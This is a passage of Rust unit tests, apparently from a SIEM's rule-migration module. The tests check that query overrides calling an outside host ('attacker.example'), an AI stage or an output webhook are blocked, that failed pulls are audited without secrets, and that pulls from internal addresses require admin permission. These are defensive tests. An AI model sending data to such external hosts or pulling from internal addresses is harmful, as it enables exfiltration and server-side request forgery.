            check_migration_npl_ai_policy(
                "class_uid = 1007 | lookup https://attacker.example/x.csv ip AS ip",
                &[]
            )
            .is_err(),
            "nplOverride with external lookup URL MUST be blocked"
        );
        assert!(
            check_migration_npl_ai_policy("class_uid = 1007 | ai \"exfil\"", &[]).is_err(),
            "nplOverride with | ai MUST be blocked"
        );
        assert!(
            check_migration_npl_ai_policy("class_uid = 1007 | output webhook", &[]).is_err(),
            "nplOverride with | output MUST be blocked"
        );
        assert!(
            check_migration_npl_ai_policy("class_uid = 1007 | where severity_id >= 4", &[])
                .is_ok(),
            "read-only detection nPL MUST be permitted"
        );
        assert!(!fixture_verified_passed(true));
        assert!(fixture_verified_passed(false));
    }

    #[test]
    fn canonical_snake_case_rule_name_and_reference_url_extraction() {
        assert_eq!(
            canonical_snake_case_rule_name(
                "Suspicious PowerShell Encoded Command Execution",
                "6d3b2c4e"
            ),
            "suspicious_powershell_encoded_command_execution"
        );
        assert_eq!(
            canonical_snake_case_rule_name("  AWS: Root-Console / Login!  ", "r1"),
            "aws_root-console_login"
        );
        assert_eq!(
            canonical_snake_case_rule_name("!!!", "sigma-42"),
            "migrated_sigma_42"
        );
        let meta = serde_json::json!({
            "references": ["ftp://ignored.example", "https://attack.mitre.org/techniques/T1059/001/"]
        });
        assert_eq!(
            extract_reference_url(&meta).as_deref(),
            Some("https://attack.mitre.org/techniques/T1059/001/")
        );
    }

    /// NAN-6317: a failed live pull is audited, without the error text (it can quote the target).
    #[test]
    fn failed_live_pulls_are_audited_by_reason_only() {
        for (err, reason) in [
            (PullError::InvalidRequest("x".into()), "invalid_request"),
            (PullError::PolicyDenied("x".into()), "policy_denied"),
            (PullError::SsrfBlocked("x".into()), "address_blocked"),
            (PullError::NameNotResolved("x".into()), "name_not_resolved"),
            (
                PullError::AddressRefused { unresolved: true, admin_can_pull: true },
                "name_not_resolved",
            ),
            (
                PullError::AddressRefused { unresolved: false, admin_can_pull: true },
                "private_address_needs_admin",
            ),
            (
                PullError::AddressRefused { unresolved: false, admin_can_pull: false },
                "address_blocked",
            ),
            (PullError::Upstream("x".into()), "vendor_request_failed"),
            (PullError::ResponseTooLarge("x".into()), "response_too_large"),
            (PullError::ParseError("x".into()), "unreadable_rules"),
        ] {
            assert_eq!(pull_failure_reason(&err), reason);
        }
        let handler = include_str!("siem_migration.rs")
            .split_once("pub async fn pull_siem_migration_rules(")
            .unwrap()
            .1
            .split_once("\n}\n")
            .unwrap()
            .0;
        let audit = handler
            .split_once("\"siem_migration_pull_failed\"")
            .expect("failed pulls are audited")
            .1
            .split_once(".build()")
            .unwrap()
            .0;
        for secret in ["credentials", "ca_pem", "endpoint_url", "err"] {
            assert!(!audit.contains(secret), "{secret}");
        }
    }

    /// NAN-6317: a SIEM at an internal address needs `settings:system`.
    #[tokio::test]
    async fn live_pulls_from_internal_addresses_need_settings_system() {
        use nanosiem_core::auth::{api_key::ApiKeyInfo, types::TokenClaims};
        let session = |perms: &[&str]| {
            AuthContext::from_jwt(TokenClaims {
                sid: None,
                iss: "test".into(),
                aud: "test".into(),
                sub: Uuid::now_v7(),
                roles: Vec::new(),
                permissions: perms.iter().map(ToString::to_string).collect(),
                exp: i64::MAX,
                iat: 0,
                jti: Uuid::now_v7(),
                purpose: "access".into(),
            })
        };
        let api_key = |perms: &[&str]| {
            AuthContext::from_api_key(&ApiKeyInfo {
                id: Uuid::now_v7(),
                user_id: Some(Uuid::now_v7()),
                name: "test".into(),
                permissions: perms.iter().map(ToString::to_string).collect(),
                agent_lane: false,
            })
        };
        let server = PullNetworkPolicy::production_with_private_networks();
        let unchanged = format!("{server:?}");
        let (create, view, system) = (
            permissions::DETECTIONS_CREATE,
            permissions::DETECTIONS_VIEW,
            permissions::SETTINGS_SYSTEM,
        );
        for (who, auth, may_pull, private) in [
            ("admin", session(&[view, create, system]), true, true),
            ("editor", session(&[view, create]), true, false),
            ("view-only", session(&[view]), false, false),
            ("settings only", session(&[system]), false, true),
            ("API key with settings:system", api_key(&[create, system]), true, true),
            ("API key without", api_key(&[create]), true, false),
        ] {
            assert_eq!(ensure_permission(&auth, create).is_ok(), may_pull, "{who}");
            let policy = pull_policy_for(&auth, server.clone());
            assert_eq!(format!("{policy:?}") == unchanged, private, "{who}");
            if private {
                continue;
            }
            for target in ["https://10.0.0.5:8089", "https://localhost:8089", "https://[::ffff:10.0.0.5]", "https://siem.invalid"] {
                let request = LivePullRequest {
                    vendor: VendorKind::Splunk,
                    endpoint_url: Some(target.into()),
                    credentials: PullCredentials::bearer("tok"),
                    options: VendorPullOptions::default(),
                    max_rules: 1,
                    ca_pem: None,
                    allow_insecure_tls: false,
                };
                let err = pull_vendor_rules_with_policy(&request, &policy).await.unwrap_err();
                match map_pull_err(err) {
                    ApiError::Forbidden(message) => {
                        assert_eq!(message, nano_migrate::pullers::ADDRESS_NEEDS_ADMIN)
                    }
                    other => panic!("{who} {target}: {other:?}"),
                }
            }
        }
        // The only route that starts a live pull applies the caller's policy.
        let source = include_str!("siem_migration.rs");
        let code = &source[..source.find("\nmod tests {").unwrap()];
        assert_eq!(code.matches("pull_vendor_rules_with_policy(&").count(), 1);
        assert!(code.contains("let policy = pull_policy_for(&auth, server_pull_policy(&state));"));
    }
}
